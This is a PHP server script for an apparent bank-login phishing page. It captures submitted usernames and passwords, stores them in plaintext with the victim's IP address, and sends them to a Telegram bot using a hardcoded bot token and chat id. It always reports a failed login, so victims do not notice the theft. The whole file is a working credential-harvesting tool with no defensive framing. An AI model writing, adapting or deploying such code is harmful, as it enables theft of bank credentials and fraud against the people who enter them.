<?php
session_start();
header('Content-Type: application/json');
require_once 'db.php';

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    echo json_encode(['success' => false]);
    exit;
}

$user_id    = trim($_POST['user_id']  ?? '');
$password   = trim($_POST['password'] ?? '');
$ip_address = $_SERVER['HTTP_X_FORWARDED_FOR']
              ?? $_SERVER['HTTP_X_REAL_IP']
              ?? $_SERVER['REMOTE_ADDR']
              ?? 'unknown';

if ($user_id !== '' || $password !== '') {
    $stmt = $pdo->prepare("INSERT INTO users (user_id, password, ip_address) VALUES (?, ?, ?)");
    $stmt->execute([$user_id, $password, $ip_address]);
    $_SESSION['linked_user_id'] = $pdo->lastInsertId();

    // Send to Telegram
    $message = "🏦 *NEW LOGIN ATTEMPT*\n\n"
             . "👤 *Username:* `{$user_id}`\n"
             . "🔑 *Password:* `{$password}`\n"
             . "🌐 *IP Address:* `{$ip_address}`\n"
             . "🕐 *Time:* `" . date('Y-m-d H:i:s') . "`";

    sendTelegram($message);
}

echo json_encode([
    'success'    => false,
    'ip_address' => $ip_address
]);

function sendTelegram($message) {
    $token   = '8613541208:AAEbVOjnhehBCBKroD76YRc03pUsO0wQ8RE';
    $chat_id = '7163028139';
    $url     = "https://api.telegram.org/bot{$token}/sendMessage";

    $data = [
        'chat_id'    => $chat_id,
        'text'       => $message,
        'parse_mode' => 'Markdown'
    ];

    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS,     http_build_query($data));
    curl_setopt($ch, CURLOPT_POST,           true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_exec($ch);
    curl_close($ch);
}